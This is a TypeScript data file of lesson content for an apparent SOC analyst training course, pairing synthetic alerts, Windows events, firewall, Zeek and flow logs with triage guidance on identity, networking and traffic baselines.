// ============================================================
// CyberRange SOC — Academy 5.0 lesson enrichment · SOC-101 (L1)
// Per-lesson overlay: practical intro, prerequisite chain,
// normal-vs-suspicious baseline, synthetic evidence artifacts,
// interview preparation, authoritative references and the
// structured summary. Merged by academy-enrich.ts; the lesson
// ids must match the SOC-101 catalogue exactly.
// All log samples are SYNTHETIC TRAINING DATA written for this
// lesson. Public addresses use RFC 5737 documentation ranges;
// internal addresses use RFC 1918 space.
// ============================================================

import type { TrackEnrichment } from './academy-enrich'

export const L1_ENRICH: TrackEnrichment = {

  'l1-01': {
    intro: 'Everything else in this course assumes you know what a SOC is for, so this lesson sets the frame before any technology appears: a SOC exists to collapse the time between a compromise happening and the organization knowing about it. The practical problem you will face on shift is working a queue of machine-generated alerts with incomplete context, and deciding — safely and repeatably — which ones deserve a human escalation. Learn the mission, the stack and the metrics now, and every later lesson will have somewhere to attach to.',
    prereqs: [],
    baseline: [
      { context: 'Queue volume across a shift', normal: 'Steady flow of low/medium alerts; spikes after new detections ship or during scans and patching windows', suspicious: 'Sudden silence (possible logging outage — check sensor health before celebrating) or a wall of criticals from one rule (tuning problem or real campaign)', note: 'Compare against the same weekday last week; confirm forwarder/agent heartbeat before interpreting quiet as safe' },
      { context: 'Alert sources', normal: 'Alerts from many detection families: identity, endpoint, email, network', suspicious: 'One feed or one host generating a disproportionate share, or alerts that only ever close as false positives', note: 'A quick | stats count by rule/source query shows concentration; concentration is a tuning conversation, not an incident by itself' },
      { context: 'Escalation rate', normal: 'A minority of triaged alerts escalate — most close as benign or false positive', suspicious: 'An analyst escalating nearly everything (context gaps), or never escalating (rubber-stamping)', note: 'Review a sample of your own closed tickets against their evidence — the ticket trail is the audit' },
    ],
    evidence: [
      {
        label: 'A SIEM alert card as the queue presents it', source: 'SIEM detection engine, rendered into the triage queue (synthetic training data)',
        kind: 'other',
        content: `rule_name: Impossible travel - suspicious sign-in
severity: High
user: amara.okoye@corp.example
source_ips: 203.0.113.44, 198.51.100.7
countries: [KE, NL]
event_times: 2026-03-14T09:12Z, 2026-03-14T11:47Z
detection: two interactive sign-ins < 4h apart from geographically
  separated locations, one outside the user's 30-day baseline`,
        fields: [
          { name: 'rule_name', meaning: 'the detection that fired — read its logic before trusting the title' },
          { name: 'severity', meaning: 'the rule\'s configured severity; priority comes from severity × asset context' },
          { name: 'user', meaning: 'the identity anchor you will enrich first (role, HR status, travel history)' },
          { name: 'source_ips', meaning: 'both endpoints of the "impossible" pair — enrich both before concluding' },
          { name: 'event_times', meaning: 'UTC timestamps of the two sign-ins; check they are truly sequential, not a clock or ordering artifact' },
        ],
        proves: 'When correlated with VPN, device and HR context: whether two sessions could plausibly belong to the same human, or whether credential misuse is likely',
        doesNotProve: 'Compromise by itself — VPN exits, corporate proxies and travel all produce impossible-travel alerts that close as benign every day',
        correlateWith: ['VPN concentrator logs', 'Entra ID sign-in detail (device id, client app)', 'HR travel calendar'],
      },
      {
        label: 'The shift handover note you inherit', source: 'Ticketing / case management system (synthetic training data)',
        kind: 'other',
        content: `SHIFT HANDOVER — 06:00 -> 14:00, 2026-03-15
Queue owner: next analyst takes over at 06:05.

CARRIED OVER:
- INC-2214 (High) impossible travel / amara.okoye — evidence gathered,
  awaiting VPN log retention pull; do NOT close before that arrives.
- TKT-8841 (Med) soc101-ms-14 vulnerability scan noise — known scanner,
  ticket parked for the detection team to tune exclusions.

KNOWN ISSUES:
- Mail gateway log forwarder flaky 02:00-02:20 UTC — gap is expected.
- New detection "OAuth consent grant" shipped 13:40; expect volume.`,
        fields: [
          { name: 'CARRIED OVER', meaning: 'open work with its state — the difference between inheriting a case and inheriting a mystery' },
          { name: 'KNOWN ISSUES', meaning: 'environment context that changes how you read the next 8 hours of alerts' },
        ],
        proves: 'Continuity of investigation state across shifts — nothing is re-triaged from zero',
        doesNotProve: 'Anything about the incidents themselves; the note is analyst commentary, not evidence',
        correlateWith: ['the referenced tickets', 'the sensor-health dashboard for the named forwarder'],
      },
    ],
    interview: [
      'In one sentence: what does a SOC do, and what does it deliberately not do?',
      'Your queue goes completely silent at 03:00. Walk me through your first three actions.',
      'What is dwell time, and which SOC metric exists specifically to shrink it?',
    ],
    refs: [
      { label: 'NIST Cybersecurity Framework (CSF) 2.0, 2024 — the GOVERN and DETECT functions', note: 'frames detection as a governed organizational capability, not a room full of screens' },
      { label: 'MITRE ATT&CK: Design and Philosophy (white paper, updated releases)', note: 'the rationale behind behavior-based detection that a modern SOC queue is built on' },
    ],
    summary: {
      keyPoints: [
        'The SOC mission is collapsing time-to-detect; everything on shift serves that sentence.',
        'The stack — SIEM, EDR, NDR, TI feeds, SOAR, ticketing — is a pipeline from billions of events to a few dozen human judgments.',
        'A SOC can only see what is telemetered: quiet is not automatically safe, and loud is not automatically breached.',
        'Severity is configured; priority is severity multiplied by asset and business context.',
        'Handover quality is the difference between a case and a mystery for the next analyst.',
      ],
      next: 'The next lesson maps the L1 → L2 → L3 ladder and the roles around it, so you know exactly which decisions belong to you on shift and which you are handing upward.',
    },
  },

  'l1-02': {
    intro: 'Knowing the tier ladder is practical, not ceremonial: it tells you which decisions are yours to make and which must move upward, and it calibrates what "good" looks like at your level. The on-shift problem is the escalation decision itself — every case you touch ends in close, monitor or escalate, and escalating badly (raw alert, no enrichment) is as damaging as never escalating at all. This lesson gives you the boundary lines and the promotion signals to aim at.',
    prereqs: ['l1-01'],
    baseline: [
      { context: 'L1 containment actions', normal: 'Documentation-level: isolate a host via EDR, disable an account per runbook, block an indicator', suspicious: 'An L1 re-imaging machines, deleting "suspicious" files or interviewing users — authority and skill boundaries both', note: 'Check the runbook and the authority matrix; when absent, the answer is escalate with context, not improvise' },
      { context: 'Escalation packages', normal: 'Alert evidence + enrichment + correlation + a proposed reason code', suspicious: 'A forwarded alert with "please advise", or a phone page with no ticket', note: 'Self-audit: could L2 start work without asking you a single question? If no, the package is not done' },
      { context: 'Interaction with other teams', normal: 'Coordination through tickets and documented requests', suspicious: 'Verbal-only requests, or direct changes in systems the SOC does not own', note: 'The ticket is the memory of the request — undocumented actions are invisible to the next analyst' },
    ],
    evidence: [
      {
        label: 'Event 4720 — user account created (with creator context)', source: 'Windows Security log, Domain Controller (synthetic training data)',
        kind: 'winevent',
        content: `EventID: 4720
TimeCreated: 2026-03-14T21:40:11.302Z
TargetUserName: svc_patch
TargetDomainName: CORP
SubjectUserName: INTUNE$
SubjectDomainName: CORP
TargetSid: S-1-5-21-...-1106
Machine: corp-wks-0142.corp.example`,
        fields: [
          { name: 'TargetUserName', meaning: 'the account that now exists — the thing the alert is about' },
          { name: 'SubjectUserName', meaning: 'WHO created it — a machine account like INTUNE$ points at automated provisioning, a human admin name needs change-ticket correlation' },
          { name: 'TimeCreated', meaning: 'UTC creation time; compare with deployment windows and change tickets' },
          { name: 'Machine', meaning: 'where the event was logged — local account vs domain account changes scope entirely' },
        ],
        proves: 'Who created which account, when and on which system — and, with sibling events, whether the action is part of a synchronized fleet operation',
        doesNotProve: 'Intent — automation, admins and attackers all create accounts; the creator identity plus change records are what separate them',
        correlateWith: ['change management tickets', 'peer hosts for synchronized events', 'group-membership events (4728/4732) for privilege'],
      },
      {
        label: 'An escalation package worth inheriting', source: 'Ticketing system (synthetic training data)',
        kind: 'other',
        content: `INC-2231 — escalation from L1 (amara.okoye case, impossible travel)
SUMMARY: Likely benign — personal VPN overlap during approved travel.
EVIDENCE:
 1. Entra sign-ins 09:12 (KE, residential ASN) and 11:47 (NL, known
    commercial VPN exit) — raw events attached.
 2. Corporate VPN concentrator shows the SAME user connected via the
    corporate client from the usual city at 11:46.
 3. HR travel calendar: approved trip, returned 2026-03-13.
 4. Prior ticket TKT-8412: same pattern closed benign last month.
RECOMMENDED ACTION: close as benign true positive, reason
 "personal-VPN overlap on approved travel"; ask policy team about
 personal VPN guidance. NOT escalating to compromise investigation.`,
        fields: [
          { name: 'SUMMARY', meaning: 'the conclusion first — a reader in a hurry still gets it right' },
          { name: 'EVIDENCE', meaning: 'numbered, each item a fact with its source, not a feeling' },
          { name: 'RECOMMENDED ACTION', meaning: 'a proposed disposition with its reason code — the L2 can disagree productively' },
        ],
        proves: 'That the triage work is complete and reviewable — the package is the L1 product',
        doesNotProve: 'The conclusion is final — L2 exists precisely to re-test it with deeper tooling',
        correlateWith: ['the attached raw events', 'the prior ticket referenced'],
      },
    ],
    interview: [
      'What belongs in an escalation package, and what does "escalating without context" cost the team?',
      'You find activity that your runbook covers — but the fix requires rebooting a production database server. What do you do?',
      'How do L1 and L2 accountability differ on the same incident?',
    ],
    refs: [
      { label: 'NIST SP 800-61 Computer Security Incident Handling Guide (Rev. 2, 2012; check CSRC for newer revisions) — sections on incident handling staff structure', note: 'the classic mapping of roles, authority and escalation in incident response' },
    ],
    summary: {
      keyPoints: [
        'L1 owns first-touch classification, enrichment and documentation-level containment; L2 owns investigation and scoping; L3 hunts, engineers detections and leads majors.',
        'The escalation package — not the alert — is the L1 product; it should let L2 start without questions.',
        'Authority boundaries exist in runbooks; when the runbook is silent, escalate rather than improvise.',
        'Promotion follows demonstrated next-tier behavior, with documentation quality as the most visible signal.',
      ],
      next: 'The next lesson grounds the vocabulary every ticket is written in — CIA, AAA and defense in depth — so your classifications and severity judgments have a shared professional language.',
    },
  },

  'l1-16': {
    intro: 'Every severity call, every escalation and every stakeholder conversation eventually leans on the vocabulary of risk and controls — and vague use of "confidentiality breach" or "we need a control" is how analysts lose credibility. The on-shift problem: turning "something bad might be happening" into a defensible statement about which property of which asset is threatened, by what, and what control should have caught it. This lesson makes that vocabulary precise.',
    prereqs: ['l1-01'],
    baseline: [
      { context: 'Impact language in tickets', normal: 'Impact tied to a concrete CIA property of a named asset ("availability of the payment API")', suspicious: 'Generic doom ("hacker on the network") with no asset, property or consequence named', note: 'Rewrite the sentence until it names asset + property + consequence — if you cannot, the impact claim is not yet supported' },
      { context: 'Control recommendations', normal: 'Point at a control type and layer ("detective control at the identity layer")', suspicious: '"We should buy a better product" with no layer, type or gap analysis', note: 'Map the incident path against defense in depth and name the layer where detection happened vs where it should have' },
      { context: 'Risk statements', normal: 'Threat + vulnerability + impact, stated separately', suspicious: '"Risk is high" with the three components collapsed into a vibe', note: 'If any of the three is unknown, the honest ticket says so — unknown vulnerability is a scoping task, not a filler' },
    ],
    evidence: [
      {
        label: 'Impact assessment expressed in CIA terms', source: 'Analyst documentation in a ticket (synthetic training data)',
        kind: 'other',
        content: `Ticket INC-2240 — draft impact assessment (L1)

ASSET: finance-file-02 (internal share, corp.example)
CONFIDENTIALITY: exposed — share permissions changed to
  "Everyone: Read" at 02:14 by CORP\\svc_backup (event 5143).
INTEGRITY: no modifications observed in the window (SMB
  write events: none — see query Q2 in appendix).
AVAILABILITY: unaffected — share online throughout.

EXPOSURE ESTIMATE: any authenticated domain user, 02:14-04:50
  (window closed by remediation action R-1).
NOT ESTABLISHED: whether any user actually READ the exposed
  files — share access auditing (event 5145) is not enabled on
  this server. Flagged as coverage gap for detection engineering.`,
        fields: [
          { name: 'ASSET', meaning: 'the specific thing affected — not "the network"' },
          { name: 'CONFIDENTIALITY / INTEGRITY / AVAILABILITY', meaning: 'each property assessed with its evidence, or explicitly not established' },
          { name: 'NOT ESTABLISHED', meaning: 'the coverage gap stated honestly — this line drives the detection-engineering follow-up' },
        ],
        proves: 'A structured, auditable impact statement a stakeholder can act on',
        doesNotProve: 'Actual data loss — reading was not auditable; the assessment says exactly that instead of guessing',
        correlateWith: ['share permission change events (5143)', 'file write events', 'the detection-coverage backlog'],
      },
      {
        label: 'Logon events mapped to AAA', source: 'Windows Security log (synthetic training data)',
        kind: 'winevent',
        content: `# Authentication — proving who you are
EventID 4624  Logon success (account, logon type, source)
EventID 4625  Logon failure (account, substatus = why)
EventID 4768  Kerberos TGT requested (identity + password knowledge)

# Authorization — proving what you may do
EventID 4672  Special privileges assigned to new logon
EventID 4663  Attempt to access object (with granted/removed perms)

# Accounting — recording what happened
Any forwarded event in the SIEM with UTC timestamps and
  source host = the record your audits and timelines are built from`,
        fields: [
          { name: 'Authentication events', meaning: 'identity proof — the "A" your credential-theft detections read' },
          { name: 'Authorization events', meaning: 'permission checks — where privilege abuse becomes visible' },
          { name: 'Accounting events', meaning: 'the durable, timestamped record — without it there is no timeline and no audit' },
        ],
        proves: 'That AAA is not exam trivia: each A names a log family you will query daily',
        doesNotProve: 'That a successful authentication means the legitimate human — that is exactly the gap attackers abuse with stolen credentials',
        correlateWith: ['identity enrichment (HR/CMDB)', 'impossible-travel and MFA detections'],
      },
    ],
    interview: [
      'Take ransomware: which CIA properties does it attack, in what order, and how does that ordering shape containment priorities?',
      'Give me a detective control, a preventive control and a corrective control for the same scenario — phishing.',
      'Why is "the risk is high" not a risk statement? Rebuild it properly.',
    ],
    refs: [
      { label: 'ISO/IEC 27000 family — vocabulary for information security concepts (terms for CIA, risk and controls)', note: 'the neutral, vendor-free definitions your audit and GRC colleagues use' },
      { label: 'NIST SP 800-53 Rev. 5 control catalog (families like AC, AU, SI)', note: 'browse the families to see control types organized by what they protect' },
    ],
    summary: {
      keyPoints: [
        'Impact statements name asset + CIA property + consequence; anything vaguer is not an assessment.',
        'AAA maps directly onto log families you query daily — authentication, authorization and accounting events.',
        'Defense in depth is an audit tool: map where an attack path was caught versus where it should have been caught.',
        'Stating what is NOT established (coverage gaps) is part of professional documentation, not an admission of failure.',
      ],
      next: 'Next, the defender\'s dilemma and the threat-actor landscape — why attackers only need one gap while you defend everything, and how that asymmetry shapes triage judgment.',
    },
  },

  'l1-17': {
    intro: 'Triage judgment collapses without a mental model of who actually attacks organizations and why — the same technical event is routine for a commodity phishing campaign and alarming for a targeted operation. The on-shift problem: reading an alert with just enough actor context to set priority honestly, without sliding into attribution theater. This lesson builds that spectrum — script kiddies to nation-states — and the attack-surface thinking that connects it to your estate.',
    prereqs: ['l1-16'],
    baseline: [
      { context: 'Sophistication signals in an L1 alert', normal: 'Commodity indicators: mass phishing, known malware families, off-the-shelf tooling', suspicious: 'Purpose-built lures naming internal systems, zero detection hits across the estate, patient multi-week low-rate activity', note: 'Sophistication is a judgment from stacking evidence, never from a single fancy technique — note it as a hypothesis in the ticket' },
      { context: 'Targeting assessment', normal: 'Your org in a blast radius with thousands of others (BCC lists, generic lures)', suspicious: 'Pretexting that uses real colleague names, real project names, or targets a specific admin\'s credential', note: 'Targeted-ness changes urgency and who gets paged — but a generic lure that one specific user fell for is still an incident' },
      { context: 'Attack surface conversations', normal: 'Periodic asset-criticality reviews with owners', suspicious: 'Unknown assets appearing in alerts — a CMDB gap that is itself a finding', note: 'Every alert on an unknown asset is free reconnaissance for the SOC: use it to fix the inventory' },
    ],
    evidence: [
      {
        label: 'Two phishing lures, two threat models', source: 'Email security gateway quarantine (synthetic training data)',
        kind: 'email',
        content: `--- LURE A (commodity blast) ---
From: "IT Helpdesk" <secure@mail-verify-example.net>
To: undisclosed-recipients:;
Subject: Your mailbox will be deactivated in 24 hours
Link: hxxps://mail-verify-example[.]net/owa/login

--- LURE B (targeted pretext) ---
From: "Dana Whitfield (CFO)" <d.whitfield.assistant@lookalike-example.com>
To: ap-team@corp.example
Subject: Vendor payment change — Meridian contract (urgent, confidential)
Body: names the real CFO, the real vendor and a real contract
      number; asks for a bank-detail change "before Friday close".`,
        fields: [
          { name: 'To: undisclosed-recipients', meaning: 'mass distribution — commodity blast radius, not selection' },
          { name: 'lookalike domain', meaning: 'registered lookalike of your real domain — implies pre-operation reconnaissance of YOUR org' },
          { name: 'internal specifics (Lure B)', meaning: 'real names, real vendor, real contract — the attacker studied you; this is BEC-grade targeting' },
          { name: 'Action requested', meaning: 'credential harvest (A) vs payment fraud (B) — different playbooks, different stakeholders' },
        ],
        proves: 'With header authentication results and domain age: the difference between a blast you ride out and a targeted operation warranting a proactive sweep',
        doesNotProve: 'Who the attacker is — attribution is an intelligence function, not an L1 deliverable',
        correlateWith: ['email authentication results (SPF/DKIM/DMARC)', 'domain registration data (WHOIS/RDAP)', 'finance process owners for BEC'],
      },
      {
        label: 'Attack surface inventory view', source: 'CMDB / asset inventory (synthetic training data)',
        kind: 'other',
        content: `ASSET              OWNER        CRITICALITY   TELEMETRY          EXPOSURE
corp-dc-01         Identity      Critical       EDR+Sysmon+DNS    internal only
finance-app-03     Finance       High           EDR               internal, partner VPN
sales-wks-0142     Sales ops     Medium         EDR               internet-facing VPN
kiosk-lobby-01     Facilities    Low            agent ONLY (logs)  physical lobby
UNKNOWN 10.10.44.9 (no owner)  —  no agent, no forwarder  —  seen in flow logs

NOTE: the unowned 10.10.44.9 asset generated 3 firewall alerts this
week. Inventory gap filed as FINDING-44 before any conclusion about
its traffic can be trusted.`,
        fields: [
          { name: 'CRITICALITY', meaning: 'business impact weighting — what turns severity into priority' },
          { name: 'TELEMETRY', meaning: 'what you can and cannot investigate on this asset — the blind-spot column' },
          { name: 'EXPOSURE', meaning: 'network position — internet-facing assets raise the prior for real attack' },
          { name: 'UNKNOWN row', meaning: 'an inventory failure; investigate enough to classify, then fix the inventory' },
        ],
        proves: 'A defensible basis for prioritizing the SAME alert differently on different assets',
        doesNotProve: 'Completeness — a CMDB is a model, not the network; unknown-asset findings keep it honest',
        correlateWith: ['flow logs for unmanaged assets', 'vulnerability scan coverage', 'network team\'s switch inventory'],
      },
    ],
    interview: [
      'Why does the defender\'s dilemma change how you prioritize — name the asymmetry precisely.',
      'Same malware hash on a lobby kiosk and a domain controller: walk me through your differing triage.',
      'What makes you describe an alert as "targeted" in a ticket, and what should that word NOT imply?',
    ],
    refs: [
      { label: 'MITRE ATT&CK Enterprise matrix — Groups and Campaigns knowledge bases', note: 'real-world actor behavior profiles without needing attribution to use them' },
      { label: 'CIS Critical Security Controls v8 — Control 1 (Inventory of Enterprise Assets) and Control 2 (Software)', note: 'the authoritative argument for why the inventory IS a security control' },
    ],
    summary: {
      keyPoints: [
        'Attackers pick the cheapest path that works; defenders must cover every path — that asymmetry is the defender\'s dilemma.',
        'Actor sophistication is inferred from stacked evidence (targeting, tooling, patience), never a single technique, and it is stated as a hypothesis.',
        'Asset criticality and exposure turn identical technical events into different priorities.',
        'Unowned or untelemetered assets are findings, not annoyances — each one shrinks your blind spots permanently.',
      ],
      next: 'With the defender\'s frame set, the next two lessons build the networking foundation that most of your alert evidence is written in — addressing first, then what normal traffic actually looks like.',
    },
  },

  'l1-03': {
    intro: 'Most SOC evidence is network evidence, and network evidence is written in addresses, protocols and ports — reading it fluently is the difference between guessing and investigating. The on-shift problem: given an alert with two IPs, a port and a protocol, decide what that conversation plausibly is, who is inside versus outside, and what to look up next. This lesson covers the addressing model and the core protocols that carry the attacks you will triage all week.',
    prereqs: [],
    baseline: [
      { context: 'Direction of a connection (outbound vs inbound)', normal: 'Clients initiate outbound to known service ports; servers accept inbound on published ports', suspicious: 'A workstation ACCEPTING inbound 445/3389 from another workstation — servers serve, workstations do not', note: 'Who initiated (SYN direction, or flow direction fields) matters more than which port appeared in the alert' },
      { context: 'RFC 1918 internal traffic', normal: 'East-west traffic between known subnets and service VLANs', suspicious: 'Management VLANs (where DCs live) receiving connections from guest or user VLANs', note: 'Segmentation expectations turn ordinary ports into real findings — know your site\'s VLAN map' },
      { context: 'External destinations', normal: 'CDNs, SaaS endpoints, update services, your VPN concentrator', suspicious: 'Recently registered domains, raw IP destinations with no DNS history, hosting providers you have never used', note: 'Enrich the destination (passive DNS, domain age) — never judge by "it looks weird"' },
      { context: 'Special addresses in alerts', normal: '127.0.0.1 localhost, 169.254.x APIPA after DHCP failure, 0.0.0.0 unspecified in listen sockets', suspicious: 'A "malware callback to 127.0.0.1" — almost certainly a local IPC mechanism, not C2; but loopback listeners can be reverse shells', note: 'Classify the address class BEFORE the verdict; half of exotic-address alerts are configuration artifacts' },
    ],
    evidence: [
      {
        label: 'Firewall log — deny with context', source: 'Perimeter firewall, syslog to SIEM (synthetic training data)',
        kind: 'firewall',
        content: `2026-03-14T09:12:44Z DENY TCP 10.10.24.31:51322 -> 203.0.113.7:445
  rule: block-outbound-smb  zone: user-vlan -> outside
2026-03-14T09:12:45Z DENY TCP 10.10.24.31:51323 -> 203.0.113.7:445
  rule: block-outbound-smb  zone: user-vlan -> outside
2026-03-14T09:12:47Z DENY TCP 10.10.24.31:51324 -> 203.0.113.7:445
  rule: block-outbound-smb  zone: user-vlan -> outside`,
        fields: [
          { name: 'DENY + rule name', meaning: 'the connection never completed — the firewall verdict and which policy decided it' },
          { name: '10.10.24.31:51322', meaning: 'internal RFC 1918 source, high ephemeral port = client side, the initiator' },
          { name: '203.0.113.7:445', meaning: 'external destination on SMB — outbound SMB to the internet is blocked for good reason (worms, exfil)' },
          { name: 'zone: user-vlan', meaning: 'the firewall\'s zone context — user segment attempting server protocol to the wild' },
          { name: 'repetition (3x, ascending ports)', meaning: 'client retry pattern — persistent intent, not a one-off click' },
        ],
        proves: 'That an internal host persistently attempted outbound SMB — a strong pivot/exfil-channel indicator worth endpoint follow-up',
        doesNotProve: 'That anything actually crossed — DENY means blocked; and the destination being "suspicious" needs enrichment, not vibes',
        correlateWith: ['EDR process tree on 10.10.24.31', 'DNS queries for the destination (was it resolved by name?)', 'proxy logs if any traffic did egress'],
      },
      {
        label: 'Protocol/port quick-reference the alert implies', source: 'Training reference built from IANA registries (synthetic training data)',
        kind: 'other',
        content: `Port  Protocol  Analyst note
22    SSH       admin access; brute-force and key-theft target
53    DNS       UDP usually; tunneling/exfil channel when abused
80    HTTP      cleartext — full content visible in pcap/proxy
443   HTTPS     TLS — content encrypted, metadata remains
445   SMB       Windows file/printer; lateral movement favorite
3389  RDP       remote desktop; brute force + exposure risk
25/587 SMTP     mail submission/relay; phishing infrastructure
389/636 LDAP(S) directory queries
88    Kerberos  AD authentication tickets
123   NTP       time sync — also a timing-integrity concern`,
        fields: [
          { name: 'port column', meaning: 'the well-known service PORT — a strong prior, not a guarantee (anything can run anywhere)' },
          { name: 'UDP vs TCP', meaning: 'changes behavior interpretation: scans, retransmissions and beaconing look different' },
          { name: 'analyst note', meaning: 'the attack association you will see repeatedly in detections' },
        ],
        proves: 'A fast mental map from "port in alert" to "plausible service and its abuse patterns"',
        doesNotProve: 'That the port actually carries that service — confirm with payload/protocol identification (Zeek service field, proxy categorization)',
        correlateWith: ['Zeek conn.log service field', 'proxy logs', 'EDR network events'],
      },
    ],
    interview: [
      'Classify these from memory: 172.20.16.5, 169.254.10.7, 203.0.113.44 — which is inside, and why does one indicate a DHCP problem?',
      'A workstation alert shows inbound TCP 445 from another workstation. Why is that more interesting than outbound 443?',
      'Why is "callback to 127.0.0.1" on a port almost never C2 — and what could it still be?',
    ],
    refs: [
      { label: 'RFC 1918 — Address Allocation for Private Internets (1996)', note: 'the three private ranges, verbatim' },
      { label: 'RFC 791 (IP), RFC 793 (TCP), RFC 768 (UDP)', note: 'the protocol ground truth when you need to settle how a field behaves' },
      { label: 'IANA Service Name and Transport Protocol Port Number Registry', note: 'the authoritative port table — verify before assuming' },
    ],
    summary: {
      keyPoints: [
        'First reflex on any IP pair: classify inside/outside/special (RFC 1918, loopback, APIPA, documentation ranges).',
        'Direction of initiation beats port numbers for intent: who sent the SYN answers "who wanted this".',
        'Ports are strong priors, not proof of service — payload identification confirms.',
        'Outbound SMB/RDP to the internet, and servers-behaving-like-clients, are patterns worth endpoint follow-up.',
      ],
      next: 'Addresses tell you who is talking; the next lesson teaches what NORMAL conversation volume, rhythm and destinations look like — because suspicious is a deviation from baseline, not a list of scary words.',
    },
  },

  'l1-04': {
    intro: 'The most valuable skill in triage is knowing what normal looks like — "suspicious" only means something against a baseline. The on-shift problem: an alert shows a behavior (volume, timing, destination) that LOOKS odd to a newcomer, and you must decide whether it is ordinary enterprise noise or a genuine deviation. This lesson tours the everyday traffic of a healthy estate — discovery protocols, backups, patching, scanners — so you stop re-triaging the environment\'s own routine.',
    prereqs: ['l1-03'],
    baseline: [
      { context: 'Bandwidth and flow volume', normal: 'Diurnal: busy work hours, quiet nights, backup bursts after hours, patch Tuesdays', suspicious: 'Sustained, flat, around-the-clock upload volume from one host that matches no backup or sync service', note: 'Chart bytes over 7 days by host; compare against the backup schedule and known sync clients before judging' },
      { context: 'Scheduled scanning traffic', normal: 'Vulnerability scanners run on schedule from known scanner IPs, generating bursts of connection attempts', suspicious: 'The same horizontal scan pattern from a NON-scanner IP — servers do not port-scan their neighbors', note: 'Maintain the scanner allow-list; any full-subnet sweep from an unknown source is recon to investigate' },
      { context: 'Broadcast and multicast noise', normal: 'ARP requests, mDNS, SSDP discovery chatter on local segments — continuous and harmless', suspicious: 'Those protocols appearing across routed boundaries where they cannot naturally cross', note: 'L2 chatter crossing L3 boundaries means something is bridging/tunneling — worth understanding why' },
      { context: 'After-hours activity', normal: 'Backups, maintenance windows, update fetches, batch jobs, overnight builds', suspicious: 'Interactive logons (type 2/10) at 03:00 on a server with no change ticket', note: 'Cross-reference the maintenance calendar; the calendar is as much evidence as any log' },
    ],
    evidence: [
      {
        label: 'Zeek conn.log — what a healthy hour looks like', source: 'Zeek sensor on the core segment (synthetic training data)',
        kind: 'zeek',
        content: `# ts            id.orig_h      id.resp_h       proto  service  duration  orig_bytes
09:12:01.104    10.10.24.31    10.20.5.10      tcp    http     0.012     451
09:12:01.220    10.10.24.31    10.20.5.10      tcp    http     0.008     390
09:12:02.871    10.10.24.31    10.20.8.20      tcp    ssl      12.441    21084
09:12:03.001    10.10.24.31    10.20.8.21      tcp    ssl      8.117     15230
09:12:03.555    10.20.5.10     10.30.1.5       tcp    -        0.003     0
# hundreds more like these: workstations -> app servers (http/ssl),
# app servers -> database tier, all in RFC 1918, all short-lived`,
        fields: [
          { name: 'id.orig_h -> id.resp_h', meaning: 'the conversation pair; RFC 1918 on both sides = east-west internal' },
          { name: 'service', meaning: 'Zeek\'s identified application protocol — payload-confirmed, not port-guessed' },
          { name: 'duration', meaning: 'human browsing = many short flows; long-lived steady flows = sessions/tunnels — both normal in context' },
          { name: 'orig_bytes', meaning: 'payload volume — the field your volume baselines are built on' },
        ],
        proves: 'What ordinary east-west conversation rhythm and volume look like — the reference picture for "is this odd?"',
        doesNotProve: 'Safety — normal-looking flows carry attacks too; this is the baseline layer, not a verdict',
        correlateWith: ['per-host volume baselines over 7-30 days', 'CMDB roles for the IPs involved'],
      },
      {
        label: 'Scanner traffic vs covert scan — same shape, different source', source: 'Flow telemetry (synthetic training data)',
        kind: 'netflow',
        content: `# Scheduled vuln scan (KNOWN scanner 10.20.9.40, Tue 02:00 policy)
02:00:11  10.20.9.40 -> 10.30.2.0/24  tcp many ports  bursts  source=scanner-pool
02:00:11  10.20.9.40 -> 10.30.3.0/24  tcp many ports  bursts  source=scanner-pool

# Same SHAPE, wrong source (workstation 10.10.24.31, Thursday 14:22)
14:22:07  10.10.24.31 -> 10.30.2.14   tcp 22,80,135,445,3389  probes
14:22:09  10.10.24.31 -> 10.30.2.15   tcp 22,80,135,445,3389  probes
14:22:11  10.10.24.31 -> 10.30.2.16   tcp 22,80,135,445,3389  probes
# 40+ servers in 6 minutes, sequential, from a USER workstation`,
        fields: [
          { name: 'source=scanner-pool', meaning: 'context tag: authorized, scheduled, expected — the allow-list doing its job' },
          { name: 'sequential targets', meaning: 'ascending IPs = systematic sweep, the scan signature regardless of who scans' },
          { name: 'port set 22,80,135,445,3389', meaning: 'classic Windows recon shortlist — what attacker tooling checks first' },
          { name: 'wrong source class', meaning: 'the deciding context: users\' workstations have no business sweeping server subnets' },
        ],
        proves: 'The difference between authorized scanning and reconnaissance is SOURCE + SCHEDULE, not the traffic shape',
        doesNotProve: 'That the workstation sweep is an attacker — a misconfigured admin tool does this too; the endpoint explains why',
        correlateWith: ['EDR process tree on the sweeping host', 'admin tool inventory', 'change calendar (new scan deployed?)'],
      },
    ],
    interview: [
      'Name five sources of "suspicious-looking" traffic that are healthy enterprise routine.',
      'A host uploads 2 GB nightly at 02:00. What do you check before calling it exfiltration?',
      'How would you explain to a new analyst why we maintain a scanner allow-list?',
    ],
    refs: [
      { label: 'RFC 2131 — Dynamic Host Configuration Protocol (see normal DHCP chatter)', note: 'explains the periodic renewal noise every segment shows' },
      { label: 'Zeek documentation — conn.log reference', note: 'the field semantics of your most-used network telemetry' },
    ],
    summary: {
      keyPoints: [
        'Suspicious is a deviation from a baseline you can state, not a feeling — learn the estate\'s daily rhythm.',
        'Scans from scanners are Tuesday; the same shape from a user workstation is reconnaissance until proven otherwise.',
        'After-hours patterns (backups, patching, batch) explain most "weird timing" alerts — check the maintenance calendar first.',
        'Volume judgments need 7-30 day baselines, not one interesting hour.',
      ],
      next: 'Next you will add the identity layer: accounts, groups and the AD event IDs that anchor almost every alert you will touch.',
    },
  },

  'l1-18': {
    intro: 'Identity is the perimeter you actually defend, and most L1 alerts are identity alerts in disguise — logons, lockouts, group changes, ticket requests. The on-shift problem: read a directory event and know instantly whether the account type, logon type and target group make the event routine or alarming. This lesson builds the AD mental model and the event vocabulary that everything from phishing cases to privilege-escalation triage hangs on.',
    prereqs: ['l1-03'],
    baseline: [
      { context: 'Failed logons (4625)', normal: 'Scattered failures from users typoing passwords, service accounts with stale credentials after rotation, MDM devices renewing', suspicious: 'Many failures across MANY accounts from one source (spraying), or many failures on ONE privileged account in minutes (targeted brute force)', note: 'Group failures by target account vs by source — the grouping direction names the attack pattern' },
      { context: 'Group membership changes (4728/4732/4756)', normal: 'Documented onboarding/offboarding, admin workflow through approved tooling', suspicious: 'Addition to Domain Admins/Enterprise Admins outside change windows, or self-service additions by the member-to-be', note: 'Privileged group changes deserve change-ticket correlation every time — no exceptions' },
